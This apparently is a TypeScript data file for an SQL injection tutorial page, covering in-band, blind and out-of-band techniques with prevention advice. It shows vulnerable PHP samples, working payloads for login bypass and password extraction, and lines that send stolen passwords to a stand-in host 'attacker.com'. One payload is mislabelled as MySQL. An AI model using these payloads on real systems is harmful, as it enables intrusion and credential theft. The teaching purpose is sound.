import { type Components } from "../../../../components/Documentation"

export const SQLInjection: Components[] = [
    {
        title: "SQL Injection",
        definitions: [
            "SQL Injection is a code injection technique that exploits a security vulnerability in an application's software by inserting malicious SQL statements into an entry field for execution.",
            "An attack vector where untrusted input is concatenated with SQL queries, allowing an attacker to alter query logic, access unauthorized data, or execute arbitrary commands on the database server.",
            "It's like tricking a website into running your own database commands instead of the ones the website intended, by typing special text into input fields."
        ],
        lists: [
            // Core Concepts / Features
            {
                title: "SQL Injection Fundamentals",
                definitions: [
                    "The foundational understanding of how SQL injection vulnerabilities arise from insecure handling of user-supplied data in SQL queries.",
                    "The root cause is the mixing of code (SQL) and data (user input) without proper separation, allowing an attacker to alter the intended query structure.",
                    "It's like learning why putting user input directly into a database command is dangerous and what can happen if you do."
                ],
                sublists: [
                    {
                        header: "Syntax",
                        syntax: {
                            codeExamples: [
                                {
                                    description: "Vulnerable PHP code (MySQLi without prepared statements)",
                                    code: "<?php\n$id = $_GET['id'];\n$query = \"SELECT * FROM users WHERE id = $id\";\n$result = mysqli_query($conn, $query);\n?>",
                                    explanations: [
                                        "The `$id` variable is directly inserted into the SQL string.",
                                        "No validation or parameterization is performed.",
                                        "An attacker can supply `1 OR 1=1` as `id` to modify the query logic."
                                    ]
                                },
                                {
                                    description: "Common injection payloads for testing",
                                    code: "' OR '1'='1\n' OR '1'='1' --\n' UNION SELECT NULL--\n' AND 1=1--\n' AND SLEEP(5)--",
                                    explanations: [
                                        "These payloads attempt to break out of the intended SQL syntax.",
                                        "They are used to test if input is directly interpreted as SQL.",
                                        "Variations depend on the original query structure and database type."
                                    ]
                                },
                                {
                                    description: "General rules for constructing SQL injection payloads",
                                    code: "1. Identify the injection point (e.g., WHERE clause, ORDER BY, etc.).\n2. Determine the database type and version (if possible).\n3. Break out of the existing string or numeric context.\n4. Comment out any trailing query parts using -- or #.\n5. Use UNION SELECT to combine results when column count matches.",
                                    explanations: [
                                        "Injection often requires closing a quote or parenthesis first.",
                                        "Commenting prevents syntax errors from remaining query text.",
                                        "UNION attacks require knowledge of the number and types of columns."
                                    ]
                                }
                            ],
                        }
                    },
                    {
                        header: "Examples",
                        examples: [
                            {
                                description: "Classic login bypass using SQL injection",
                                codeExamples: [
                                    {
                                        description: "Vulnerable authentication query (PHP)",
                                        code: "<?php\n$username = $_POST['username'];\n$password = $_POST['password'];\n$query = \"SELECT * FROM users WHERE username = '$username' AND password = '$password'\";\n// If query returns a row, login successful\n?>",
                                        explanations: [
                                            "The query concatenates username and password directly.",
                                            "An attacker can submit `admin'--` as username and any password.",
                                            "The resulting query becomes: SELECT * FROM users WHERE username = 'admin'--' AND password = 'anything'",
                                            "The `--` comments out the password check, effectively bypassing authentication."
                                        ]
                                    },
                                    {
                                        description: "Injection payload for login bypass",
                                        code: "username: admin'--\npassword: whatever",
                                        explanations: [
                                            "The single quote closes the username string, and `--` comments the rest.",
                                            "The database only checks the username, ignoring the password.",
                                            "If 'admin' exists, the attacker logs in as admin."
                                        ]
                                    }
                                ],
                                outputExample: {
                                    outputCode: "-- Successful login as 'admin' without valid password.",
                                    explanations: [
                                        "The query returns the admin row because the password condition is commented out.",
                                        "This demonstrates authentication bypass, a common SQL injection goal."
                                    ]
                                },
                                explanations: [
                                    "This is the most classic SQL injection example.",
                                    "It highlights the importance of parameterized queries."
                                ]
                            },
                            {
                                description: "Extracting data via UNION-based injection (simple)",
                                codeExamples: [
                                    {
                                        description: "Vulnerable product page with id parameter",
                                        code: "<?php\n$id = $_GET['id'];\n$query = \"SELECT name, description FROM products WHERE id = $id\";\n// Display results\n?>",
                                        explanations: [
                                            "The id parameter is numeric and directly inserted.",
                                            "An attacker can inject a UNION SELECT to retrieve other table data."
                                        ]
                                    },
                                    {
                                        description: "Payload to extract usernames and passwords",
                                        code: "1 UNION SELECT username, password FROM users--",
                                        explanations: [
                                            "Original query: SELECT name, description FROM products WHERE id = 1",
                                            "Injected query: SELECT name, description FROM products WHERE id = 1 UNION SELECT username, password FROM users--",
                                            "The UNION combines results from products and users tables.",
                                            "The `--` comments out any trailing SQL."
                                        ]
                                    }
                                ],
                                outputExample: {
                                    outputCode: "-- The page displays product name and description, but also usernames and passwords from the users table.",
                                    explanations: [
                                        "The application displays the first two columns from the combined result set.",
                                        "The attacker sees sensitive data because the column count and types match.",
                                        "This requires knowing the users table structure or brute-forcing column count."
                                    ]
                                },
                                explanations: [
                                    "UNION-based injection is powerful when the application displays query results.",
                                    "It is an in-band technique because data is retrieved in the same response."
                                ]
                            }
                        ]
                    },
                    {
                        header: "Real-World Cases",
                        definitions: [
                            "2015 TalkTalk breach: attackers used SQL injection to access personal data of over 150,000 customers, resulting in a £400,000 fine.",
                            "2008 Heartland Payment Systems: SQL injection led to the theft of 130 million credit card numbers, one of the largest breaches at the time.",
                            "2019 Fortnite vulnerability: an SQL injection flaw in Epic Games' website allowed attackers to access user accounts.",
                            "Bobby Tables XKCD comic (https://xkcd.com/327/) humorously illustrates the danger of unsanitized input in school databases."
                        ]
                    },
                    {
                        header: "Common Errors",
                        examples: [
                            {
                                description: "Using simple string escaping instead of parameterization",
                                codeExamples: [
                                    {
                                        description: "Incorrect: mysqli_real_escape_string as primary defense",
                                        code: "<?php\n$id = mysqli_real_escape_string($conn, $_GET['id']);\n$query = \"SELECT * FROM users WHERE id = '$id'\";\n?>",
                                        explanations: [
                                            "Escaping can be bypassed in certain contexts (e.g., numeric fields, LIKE clauses).",
                                            "It does not prevent all SQL injection, especially with character set issues.",
                                            "Better approach: use prepared statements."
                                        ]
                                    },
                                    {
                                        description: "Corrected: using prepared statement (MySQLi)",
                                        code: "<?php\n$stmt = $conn->prepare('SELECT * FROM users WHERE id = ?');\n$stmt->bind_param('i', $_GET['id']);\n$stmt->execute();\n?>",
                                        explanations: [
                                            "The query structure is fixed; user input is sent separately as data.",
                                            "The database treats the input as a value, not as SQL code.",
                                            "This is the recommended approach."
                                        ]
                                    }
                                ],
                                explanations: [
                                    "Escaping is not a reliable defense; parameterization is."
                                ]
                            },
                            {
                                description: "Assuming input is safe because it comes from a dropdown",
                                codeExamples: [
                                    {
                                        description: "Incorrect: trusting client-side validation",
                                        code: "// Developer assumes the 'id' comes from a dropdown, not a free-text field\n$id = $_GET['id'];\n$query = \"SELECT * FROM products WHERE id = $id\";",
                                        explanations: [
                                            "Attackers can modify requests using browser developer tools or proxies.",
                                            "Client-side validation is only for user convenience, not security.",
                                            "All input must be validated server-side."
                                        ]
                                    },
                                    {
                                        description: "Corrected: whitelist validation plus parameterization",
                                        code: "$allowed_ids = [1, 2, 3];\nif (!in_array($_GET['id'], $allowed_ids)) {\n    die('Invalid ID');\n}\n$id = $_GET['id'];\n// Then use prepared statement",
                                        explanations: [
                                            "Whitelisting ensures the input matches expected values.",
                                            "Combined with prepared statements, this provides strong defense."
                                        ]
                                    }
                                ],
                                explanations: [
                                    "Never trust client-side validation; always enforce server-side."
                                ]
                            }
                        ]
                    },
                    {
                        header: "References",
                        references: [
                            "OWASP SQL Injection - https://owasp.org/www-community/attacks/SQL_Injection",
                            "OWASP SQL Injection Prevention Cheat Sheet - https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html",
                            "PortSwigger Web Security Academy: SQL Injection - https://portswigger.net/web-security/sql-injection"
                        ]
                    }
                ]
            },
            {
                title: "In-band SQL Injection (Error-based and Union-based)",
                definitions: [
                    "In-band SQL injection refers to techniques where the attacker uses the same communication channel to both launch the attack and retrieve results. The two main subtypes are error-based and union-based.",
                    "Error-based injection leverages database error messages to extract information about the database structure or data. Union-based injection uses the SQL UNION operator to combine the results of the original query with results from injected queries.",
                    "It's like asking a question and getting the answer directly on the same page, either through error text or extra data rows."
                ],
                sublists: [
                    {
                        header: "Syntax",
                        syntax: {
                            codeExamples: [
                                {
                                    description: "Error-based payload to reveal database version (MySQL)",
                                    code: "' AND 1=CONVERT(int, @@version)--",
                                    explanations: [
                                        "CONVERT attempts to convert the version string to an integer, causing an error.",
                                        "The error message includes the version string, e.g., 'Conversion failed when converting the varchar value '8.0.36' to data type int.'",
                                        "This reveals the database type and version."
                                    ]
                                },
                                {
                                    description: "Union-based payload to retrieve usernames",
                                    code: "' UNION SELECT NULL, username, NULL FROM users--",
                                    explanations: [
                                        "The number of NULLs must match the number of columns in the original query.",
                                        "The username column is placed in a position that is displayed by the application.",
                                        "The `--` comments out the rest of the original query."
                                    ]
                                },
                                {
                                    description: "General syntax for UNION-based injection",
                                    code: "original_value UNION SELECT col1, col2, ... FROM table_name--",
                                    explanations: [
                                        "The number of columns in the SELECT must match the original query.",
                                        "Data types must be compatible with the original columns.",
                                        "Common approach: start with `UNION SELECT NULL` and increase NULLs until no error."
                                    ]
                                }
                            ],
                        }
                    },
                    {
                        header: "Examples",
                        examples: [
                            {
                                description: "Error-based injection to extract table names (MySQL)",
                                codeExamples: [
                                    {
                                        description: "Payload using extractvalue() to cause error with table name",
                                        code: "' AND extractvalue(1, concat(0x7e, (SELECT table_name FROM information_schema.tables LIMIT 1)))--",
                                        explanations: [
                                            "extractvalue() is a MySQL function that returns an error if the XPath expression is invalid.",
                                            "The subquery retrieves the first table name from information_schema.tables.",
                                            "The error message contains the table name, e.g., 'XPATH syntax error: '~users''.",
                                            "This technique can be iterated to list all tables."
                                        ]
                                    }
                                ],
                                outputExample: {
                                    outputCode: "Error: XPATH syntax error: '~users'",
                                    explanations: [
                                        "The error reveals the table name 'users'.",
                                        "The attacker can repeat with LIMIT 1 OFFSET n to get more tables."
                                    ]
                                },
                                explanations: [
                                    "Error-based injection is efficient for schema enumeration.",
                                    "It requires that errors are displayed."
                                ]
                            },
                            {
                                description: "Union-based injection to extract multiple columns",
                                codeExamples: [
                                    {
                                        description: "Vulnerable query: SELECT id, name FROM products WHERE id = $id",
                                        code: "1 UNION SELECT username, password FROM users--",
                                        explanations: [
                                            "Original query has 2 columns, so UNION SELECT also has 2 columns.",
                                            "The result set now includes product rows and user credentials.",
                                            "The application displays both columns, leaking sensitive data."
                                        ]
                                    }
                                ],
                                outputExample: {
                                    outputCode: "Product: admin / password123 (from users table)",
                                    explanations: [
                                        "The page shows values from the users table instead of just product details.",
                                        "This confirms the vulnerability and data exfiltration."
                                    ]
                                },
                                explanations: [
                                    "Union-based is powerful because it can retrieve large amounts of data in one request.",
                                    "Automated tools like SQLMap use this technique extensively."
                                ]
                            },
                            {
                                description: "Using ORDER BY to determine column count (Union-based prerequisite)",
                                codeExamples: [
                                    {
                                        description: "Payloads to find number of columns",
                                        code: "1 ORDER BY 1--\n1 ORDER BY 2--\n1 ORDER BY 3--  // if error, number of columns is 2",
                                        explanations: [
                                            "ORDER BY n sorts by the nth column.",
                                            "If n exceeds the number of columns, an error occurs.",
                                            "By incrementing n, the attacker determines the column count.",
                                            "This is often the first step in a UNION attack."
                                        ]
                                    }
                                ],
                                outputExample: {
                                    outputCode: "No error for 1 and 2, error for 3 => 2 columns",
                                    explanations: [
                                        "The error condition indicates the maximum column index.",
                                        "The attacker now knows to use two columns in the UNION SELECT."
                                    ]
                                },
                                explanations: [
                                    "Column count enumeration is critical for successful UNION injection."
                                ]
                            }
                        ]
                    },
                    {
                        header: "Real-World Cases",
                        definitions: [
                            "Many SQL injection exploits reported in bug bounty programs use union-based techniques to extract data from vulnerable endpoints.",
                            "Error-based injection has been used to quickly map databases in legacy applications during penetration tests.",
                            "The famous 'Bobby Tables' example is a form of in-band injection (though not union/error-based) that deletes a table."
                        ]
                    },
                    {
                        header: "Common Errors",
                        examples: [
                            {
                                description: "Mismatched number of columns in UNION SELECT",
                                codeExamples: [
                                    {
                                        description: "Incorrect: original query has 2 columns but UNION SELECT has 3",
                                        code: "1 UNION SELECT username, password, email FROM users--",
                                        explanations: [
                                            "Database error: 'The used SELECT statements have a different number of columns'.",
                                            "The attack fails.",
                                            "Solution: first determine column count using ORDER BY, then use correct number of NULLs."
                                        ]
                                    },
                                    {
                                        description: "Corrected: use NULL placeholders",
                                        code: "1 UNION SELECT username, password, NULL FROM users--",
                                        explanations: [
                                            "Now matches column count.",
                                            "NULL is compatible with any data type."
                                        ]
                                    }
                                ],
                                explanations: [
                                    "Column count mismatch is the most common beginner mistake in UNION injection."
                                ]
                            },
                            {
                                description: "Data type mismatch in UNION SELECT",
                                codeExamples: [
                                    {
                                        description: "Incorrect: trying to put string into numeric column",
                                        code: "1 UNION SELECT 1, 'text' FROM users--  // if second column is integer",
                                        explanations: [
                                            "Database error: 'Conversion failed when converting the varchar value 'text' to data type int.'",
                                            "The UNION fails because the data types are incompatible.",
                                            "Solution: use NULL for unknown columns or cast data."
                                        ]
                                    },
                                    {
                                        description: "Corrected: use NULL for numeric columns",
                                        code: "1 UNION SELECT 1, NULL FROM users--",
                                        explanations: [
                                            "NULL works for any data type.",
                                            "If the column is later revealed to be a string, use a string value."
                                        ]
                                    }
                                ],
                                explanations: [
                                    "Always test data types by replacing NULL with a string or number incrementally."
                                ]
                            }
                        ]
                    },
                    {
                        header: "References",
                        references: [
                            "OWASP Error-Based SQL Injection - https://owasp.org/www-community/attacks/SQL_Injection",
                            "PortSwigger SQL Injection UNION Attacks - https://portswigger.net/web-security/sql-injection/union-attacks",
                            "SQLMap Documentation - https://sqlmap.org/"
                        ]
                    }
                ]
            },
            {
                title: "Blind SQL Injection (Boolean-based and Time-based)",
                definitions: [
                    "Blind SQL injection occurs when the application does not display database errors or query results, but the attacker can infer information by sending true/false conditions (boolean-based) or causing time delays (time-based).",
                    "Boolean-based blind injection relies on observing changes in the application's response based on whether a condition is true or false. Time-based blind injection uses functions like SLEEP() or WAITFOR DELAY to cause a delay when a condition is true.",
                    "It's like asking yes/no questions to a person who only nods or stays silent, or who pauses before answering, to gradually piece together information."
                ],
                sublists: [
                    {
                        header: "Syntax",
                        syntax: {
                            codeExamples: [
                                {
                                    description: "Boolean-based payload to test condition",
                                    code: "' AND 1=1--  // true condition, application behaves normally\n' AND 1=2--  // false condition, application may return error or different response",
                                    explanations: [
                                        "If the application's response changes between the two requests, the injection is confirmed.",
                                        "Attacker can then ask specific questions, e.g., `' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a'--`.",
                                        "The response indicates whether the first character of the admin password is 'a'."
                                    ]
                                },
                                {
                                    description: "Time-based payload using SLEEP (MySQL)",
                                    code: "' OR IF(1=1, SLEEP(5), 0)--  // causes 5 second delay if true\n' OR IF(1=2, SLEEP(5), 0)--  // no delay",
                                    explanations: [
                                        "If the first request takes 5 seconds and the second does not, the condition `1=1` is confirmed true.",
                                        "Time-based is used when boolean differences are not observable.",
                                        "Functions vary by DBMS: MySQL `SLEEP()`, PostgreSQL `pg_sleep()`, SQL Server `WAITFOR DELAY '0:0:5'`."
                                    ]
                                },
                                {
                                    description: "Extracting data with boolean-based blind injection",
                                    code: "' AND (SELECT ASCII(SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1)) > 100)--",
                                    explanations: [
                                        "ASCII() converts the character to its numeric code.",
                                        "SUBSTRING extracts the first character of the password.",
                                        "The condition checks if the ASCII code is greater than 100; response tells yes/no.",
                                        "Binary search can be used to quickly find the exact value."
                                    ]
                                }
                            ],
                        }
                    },
                    {
                        header: "Examples",
                        examples: [
                            {
                                description: "Boolean-based blind injection to extract database name",
                                codeExamples: [
                                    {
                                        description: "Payloads to find first character of database name",
                                        code: "' AND (SELECT SUBSTRING(database(),1,1))='a'--\n' AND (SELECT SUBSTRING(database(),1,1))='b'--\n...\n' AND (SELECT SUBSTRING(database(),1,1))='s'--  // returns true if first char is 's'",
                                        explanations: [
                                            "`database()` returns current database name.",
                                            "The condition compares the first character to a guessed letter.",
                                            "When the response indicates true, the correct character is found.",
                                            "Repeat for each position to reveal the entire name."
                                        ]
                                    }
                                ],
                                outputExample: {
                                    outputCode: "-- For 's', the page displays 'Welcome' (normal), for other letters it displays 'Not found'.",
                                    explanations: [
                                        "The difference in response indicates the condition result.",
                                        "By iterating through all characters, the database name is reconstructed."
                                    ]
                                },
                                explanations: [
                                    "Boolean-based is reliable but tedious without automation."
                                ]
                            },
                            {
                                description: "Time-based blind injection to confirm vulnerability",
                                codeExamples: [
                                    {
                                        description: "Using IF and SLEEP in MySQL",
                                        code: "1' AND IF(1=1, SLEEP(5), 0)--  // 5 second delay\n1' AND IF(1=2, SLEEP(5), 0)--  // no delay",
                                        explanations: [
                                            "The first request will take at least 5 seconds if the condition is true.",
                                            "The second request completes immediately.",
                                            "This confirms the injection point."
                                        ]
                                    }
                                ],
                                outputExample: {
                                    outputCode: "First request: response after 5 seconds.\nSecond request: response immediately.",
                                    explanations: [
                                        "The time difference proves the condition was evaluated by the database.",
                                        "This technique works when no other output difference is visible."
                                    ]
                                },
                                explanations: [
                                    "Time-based is a last resort but very effective."
                                ]
                            },
                            {
                                description: "Extracting password hash character using time-based",
                                codeExamples: [
                                    {
                                        description: "MySQL payload to check if first char of admin password is 'a'",
                                        code: "1' AND IF((SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a', SLEEP(5), 0)--",
                                        explanations: [
                                            "If the condition is true, the query sleeps for 5 seconds.",
                                            "Attacker measures response time to infer the character.",
                                            "Repeat for all characters and positions."
                                        ]
                                    }
                                ],
                                outputExample: {
                                    outputCode: "Response delayed by 5 seconds indicates the first character is 'a'.",
                                    explanations: [
                                        "Using this method, the entire password hash can be extracted character by character.",
                                        "Automated tools can perform this extraction quickly."
                                    ]
                                },
                                explanations: [
                                    "Time-based blind injection is powerful but requires patience."
                                ]
                            }
                        ]
                    },
                    {
                        header: "Real-World Cases",
                        definitions: [
                            "Blind SQL injection was used in the 2014 breach of the U.S. Office of Personnel Management (OPM), where attackers extracted sensitive data slowly.",
                            "Many bug bounty reports involve blind injection because error messages are often disabled in production.",
                            "Automated tools like SQLMap include robust blind injection modules and are used by both attackers and penetration testers."
                        ]
                    },
                    {
                        header: "Common Errors",
                        examples: [
                            {
                                description: "Using time-based functions that are blocked or not available",
                                codeExamples: [
                                    {
                                        description: "Incorrect: using SLEEP in PostgreSQL",
                                        code: "1' AND IF(1=1, SLEEP(5), 0)--",
                                        explanations: [
                                            "PostgreSQL does not have SLEEP(); it uses pg_sleep().",
                                            "The query fails or has no effect.",
                                            "Fix: use `pg_sleep(5)` for PostgreSQL."
                                        ]
                                    },
                                    {
                                        description: "Corrected: PostgreSQL time-based payload",
                                        code: "1' AND (SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)--",
                                        explanations: [
                                            "pg_sleep(5) causes a 5-second delay.",
                                            "CASE WHEN evaluates the condition and calls the appropriate sleep."
                                        ]
                                    }
                                ],
                                explanations: [
                                    "Know the target DBMS and its delay functions."
                                ]
                            },
                            {
                                description: "Time-based injection false positives due to network latency",
                                codeExamples: [
                                    {
                                        description: "Incorrect: assuming a delay means true without baseline",
                                        code: "// Attacker sends payload with SLEEP(10) and gets response in 3 seconds\n// But the network itself has high latency",
                                        explanations: [
                                            "Response time may be affected by network conditions, not just the database delay.",
                                            "Always compare with a baseline request that should not cause a delay.",
                                            "Use multiple requests to confirm consistency."
                                        ]
                                    },
                                    {
                                        description: "Corrected: send a baseline request with condition false",
                                        code: "1' AND IF(1=2, SLEEP(5), 0)--  // should return quickly\n1' AND IF(1=1, SLEEP(5), 0)--  // should take 5 seconds",
                                        explanations: [
                                            "The false condition provides a baseline response time.",
                                            "The true condition should be significantly longer.",
                                            "A difference of several seconds confirms the delay is due to the injection."
                                        ]
                                    }
                                ],
                                explanations: [
                                    "Always establish a baseline to avoid false positives."
                                ]
                            }
                        ]
                    },
                    {
                        header: "References",
                        references: [
                            "OWASP Blind SQL Injection - https://owasp.org/www-community/attacks/Blind_SQL_Injection",
                            "PortSwigger Blind SQL Injection - https://portswigger.net/web-security/sql-injection/blind",
                            "SQLMap Blind Injection Techniques - https://github.com/sqlmapproject/sqlmap/wiki/Techniques"
                        ]
                    }
                ]
            },
            {
                title: "Out-of-band SQL Injection",
                definitions: [
                    "Out-of-band SQL injection is a technique where the attacker uses a different channel to receive data, such as DNS or HTTP requests, when the same channel is not available or too slow.",
                    "This method leverages database features that can make external network connections (e.g., `xp_dirtree` in SQL Server, `UTL_HTTP` in Oracle, or `LOAD_FILE` in MySQL with DNS exfiltration) to send data to an attacker-controlled server.",
                    "It's like asking the database to secretly send a letter to the attacker's address instead of showing the answer on the same page."
                ],
                sublists: [
                    {
                        header: "Syntax",
                        syntax: {
                            codeExamples: [
                                {
                                    description: "SQL Server DNS exfiltration using xp_dirtree",
                                    code: "'; EXEC master..xp_dirtree '//attacker.com/'+(SELECT TOP 1 password FROM users)--",
                                    explanations: [
                                        "`xp_dirtree` attempts to list files in a network share, causing a DNS lookup to the specified hostname.",
                                        "The hostname includes the result of the subquery (e.g., password) as a subdomain.",
                                        "The attacker's DNS server logs the query, revealing the data.",
                                        "Requires the database server to have outbound DNS access and `xp_dirtree` enabled."
                                    ]
                                },
                                {
                                    description: "Oracle HTTP request using UTL_HTTP",
                                    code: "'; DECLARE req UTL_HTTP.REQ; BEGIN req := UTL_HTTP.BEGIN_REQUEST('http://attacker.com/'||(SELECT password FROM users WHERE rownum=1)); END;--",
                                    explanations: [
                                        "UTL_HTTP makes an HTTP request to attacker-controlled server.",
                                        "The URL contains the data to exfiltrate.",
                                        "Requires UTL_HTTP privileges and outbound HTTP access."
                                    ]
                                },
                                {
                                    description: "MySQL DNS exfiltration using LOAD_FILE with UNC path (Windows only)",
                                    code: "'; SELECT LOAD_FILE(CONCAT('\\\\attacker.com\\', (SELECT password FROM users LIMIT 1)))--",
                                    explanations: [
                                        "LOAD_FILE with a UNC path causes a DNS lookup to attacker.com.",
                                        "The subquery result is embedded in the path.",
                                        "MySQL must have FILE privilege and secure_file_priv not set to block it."
                                    ]
                                }
                            ],
                        }
                    },
                    {
                        header: "Examples",
                        examples: [
                            {
                                description: "SQL Server out-of-band extraction of database version",
                                codeExamples: [
                                    {
                                        description: "Payload to exfiltrate version via DNS",
                                        code: "'; EXEC master..xp_dirtree '//attacker.com/'+@@version--",
                                        explanations: [
                                            "The injected query concatenates the database version to the attacker's domain.",
                                            "When executed, SQL Server attempts to resolve the hostname, sending a DNS query.",
                                            "The attacker's DNS server logs the subdomain containing the version string.",
                                            "This works even if the web application does not display any data."
                                        ]
                                    }
                                ],
                                outputExample: {
                                    outputCode: "DNS query received at attacker.com for: Microsoft SQL Server 2019....attacker.com",
                                    explanations: [
                                        "The version string is extracted from the DNS query.",
                                        "The attacker can then use this information for further exploitation."
                                    ]
                                },
                                explanations: [
                                    "Out-of-band is highly effective when direct output is suppressed.",
                                    "It requires a controlled DNS server and network egress."
                                ]
                            },
                            {
                                description: "Oracle out-of-band using UTL_HTTP to exfiltrate table name",
                                codeExamples: [
                                    {
                                        description: "Payload to send table name via HTTP request",
                                        code: "'; DECLARE req UTL_HTTP.REQ; BEGIN req := UTL_HTTP.BEGIN_REQUEST('http://attacker.com/'||(SELECT table_name FROM all_tables WHERE rownum=1)); END;--",
                                        explanations: [
                                            "The subquery retrieves the first table name from all_tables.",
                                            "The table name is appended to the URL, and an HTTP GET request is made.",
                                            "The attacker's web server logs the request and extracts the data.",
                                            "This technique can be iterated to enumerate all tables."
                                        ]
                                    }
                                ],
                                outputExample: {
                                    outputCode: "HTTP request received: GET /EMPLOYEES HTTP/1.1",
                                    explanations: [
                                        "The table name 'EMPLOYEES' appears in the URL path.",
                                        "The attacker can now target this table for further extraction."
                                    ]
                                },
                                explanations: [
                                    "Out-of-band can be used to extract large amounts of data quickly if the network allows."
                                ]
                            }
                        ]
                    },
                    {
                        header: "Real-World Cases",
                        definitions: [
                            "Out-of-band SQL injection is less common in public breaches but is frequently used in advanced penetration tests to bypass strict egress filtering.",
                            "Attackers may set up a DNS server specifically to receive exfiltrated data via DNS tunneling.",
                            "The technique is often used when the target database server is heavily firewalled but DNS queries are allowed."
                        ]
                    },
                    {
                        header: "Common Errors",
                        examples: [
                            {
                                description: "Using out-of-band functions without required privileges",
                                codeExamples: [
                                    {
                                        description: "Incorrect: executing xp_dirtree without sysadmin rights",
                                        code: "'; EXEC master..xp_dirtree '//attacker.com/test'--",
                                        explanations: [
                                            "SQL Server may return an error: 'The EXECUTE permission was denied on the object 'xp_dirtree'...'.",
                                            "The attack fails because the database user lacks privilege.",
                                            "Solution: escalate privileges or find another out-of-band function."
                                        ]
                                    },
                                    {
                                        description: "Corrected: ensure proper privileges or use alternative (e.g., xp_cmdshell if enabled)",
                                        code: "-- Enable xp_cmdshell if possible (requires sysadmin)\nEXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;\n'; EXEC xp_cmdshell 'nslookup test.attacker.com'--",
                                        explanations: [
                                            "xp_cmdshell can execute OS commands, including DNS lookups.",
                                            "Still requires sysadmin; often not available."
                                        ]
                                    }
                                ],
                                explanations: [
                                    "Privilege levels are a major obstacle for out-of-band injection."
                                ]
                            },
                            {
                                description: "Outbound connections blocked by firewall",
                                codeExamples: [
                                    {
                                        description: "Incorrect: assuming DNS exfiltration works when egress is blocked",
                                        code: "'; EXEC master..xp_dirtree '//attacker.com/data'--",
                                        explanations: [
                                            "If the database server cannot make DNS queries to external domains, the payload will fail silently or error.",
                                            "No data reaches the attacker.",
                                            "Solution: first test outbound connectivity, or use in-band/blind techniques."
                                        ]
                                    },
                                    {
                                        description: "Corrected: verify egress with a simple payload",
                                        code: "'; EXEC master..xp_dirtree '//8.8.8.8/test'--  // use a known external IP to test DNS",
                                        explanations: [
                                            "If the DNS query to 8.8.8.8 is observed, egress is possible.",
                                            "Then use attacker-controlled domain for data exfiltration."
                                        ]
                                    }
                                ],
                                explanations: [
                                    "Network restrictions can render out-of-band useless."
                                ]
                            }
                        ]
                    },
                    {
                        header: "References",
                        references: [
                            "OWASP Out-of-band SQL Injection - https://owasp.org/www-community/attacks/SQL_Injection",
                            "PortSwigger Out-of-band SQL Injection - https://portswigger.net/web-security/sql-injection/cheat-sheet",
                            "SQL Server xp_dirtree - https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-dirtree-transact-sql"
                        ]
                    }
                ]
            },
            {
                title: "Prevention and Mitigation",
                definitions: [
                    "Prevention and mitigation of SQL injection involve implementing secure coding practices and database configurations to eliminate or reduce the risk of injection attacks.",
                    "Core strategies include using parameterized queries (prepared statements), enforcing strict input validation, applying least privilege principles, and employing web application firewalls (WAFs) as a secondary defense.",
                    "It's like building a house with strong locks, an alarm system, and careful screening of visitors to keep intruders out."
                ],
                sublists: [
                    {
                        header: "Syntax",
                        syntax: {
                            codeExamples: [
                                {
                                    description: "Parameterized query in Java (JDBC PreparedStatement)",
                                    code: "String query = \"SELECT * FROM users WHERE username = ? AND password = ?\";\nPreparedStatement stmt = connection.prepareStatement(query);\nstmt.setString(1, username);\nstmt.setString(2, password);\nResultSet rs = stmt.executeQuery();",
                                    explanations: [
                                        "The `?` placeholders separate SQL code from data.",
                                        "User input is bound as parameters, never interpreted as SQL.",
                                        "The database engine treats the input as literal values.",
                                        "This is the most effective prevention technique."
                                    ]
                                },
                                {
                                    description: "Parameterized query in PHP (PDO)",
                                    code: "$stmt = $pdo->prepare('SELECT * FROM users WHERE email = :email');\n$stmt->execute(['email' => $email]);\n$user = $stmt->fetch();",
                                    explanations: [
                                        "PDO with named placeholders prevents SQL injection.",
                                        "The `execute` method binds the value safely.",
                                        "Even if `$email` contains malicious SQL, it is treated as a string."
                                    ]
                                },
                                {
                                    description: "Input validation using whitelist in Python",
                                    code: "allowed_ids = {'1', '2', '3'}\nuser_id = request.args.get('id')\nif user_id not in allowed_ids:\n    abort(400, 'Invalid ID')\n# Proceed with safe query using parameterization",
                                    explanations: [
                                        "Whitelisting ensures only known-good values are accepted.",
                                        "Combined with parameterized queries, it provides strong security.",
                                        "Blacklists are discouraged because they can be bypassed."
                                    ]
                                }
                            ],
                        }
                    },
                    {
                        header: "Examples",
                        examples: [
                            {
                                description: "Vulnerable code vs secure code in PHP",
                                codeExamples: [
                                    {
                                        description: "Vulnerable: string concatenation",
                                        code: "<?php\n$id = $_GET['id'];\n$query = \"SELECT * FROM products WHERE id = $id\";\n$result = mysqli_query($conn, $query);\n?>",
                                        explanations: [
                                            "User input is directly inserted into the query.",
                                            "An attacker can inject SQL."
                                        ]
                                    },
                                    {
                                        description: "Secure: using prepared statements",
                                        code: "<?php\n$stmt = $conn->prepare('SELECT * FROM products WHERE id = ?');\n$stmt->bind_param('i', $_GET['id']);\n$stmt->execute();\n$result = $stmt->get_result();\n?>",
                                        explanations: [
                                            "The query structure is fixed; the id is bound as an integer.",
                                            "Even if `$_GET['id']` contains SQL, it is treated as a number.",
                                            "This prevents injection completely."
                                        ]
                                    }
                                ],
                                outputExample: {
                                    outputCode: "-- Vulnerable code allows injection; secure code returns only expected rows.",
                                    explanations: [
                                        "With secure code, supplying `1 OR 1=1` as id will not change the query logic.",
                                        "The database sees the value as an integer (or rejects non-numeric input)."
                                    ]
                                },
                                explanations: [
                                    "Parameterization is the gold standard for SQL injection prevention."
                                ]
                            },
                            {
                                description: "Using an ORM (e.g., SQLAlchemy in Python)",
                                codeExamples: [
                                    {
                                        description: "ORM query (safe by default)",
                                        code: "from sqlalchemy import text\nresult = db.session.execute(\n    text('SELECT * FROM users WHERE id = :id'),\n    {'id': user_id}\n)",
                                        explanations: [
                                            "SQLAlchemy uses bound parameters even with raw SQL.",
                                            "ORM frameworks typically handle parameterization automatically.",
                                            "This reduces the risk of developers writing vulnerable code."
                                        ]
                                    }
                                ],
                                outputExample: {
                                    outputCode: "-- The query executes safely with user_id as a parameter.",
                                    explanations: [
                                        "ORMs are not a silver bullet, but they encourage safe practices.",
                                        "Developers must still avoid constructing queries with string formatting."
                                    ]
                                },
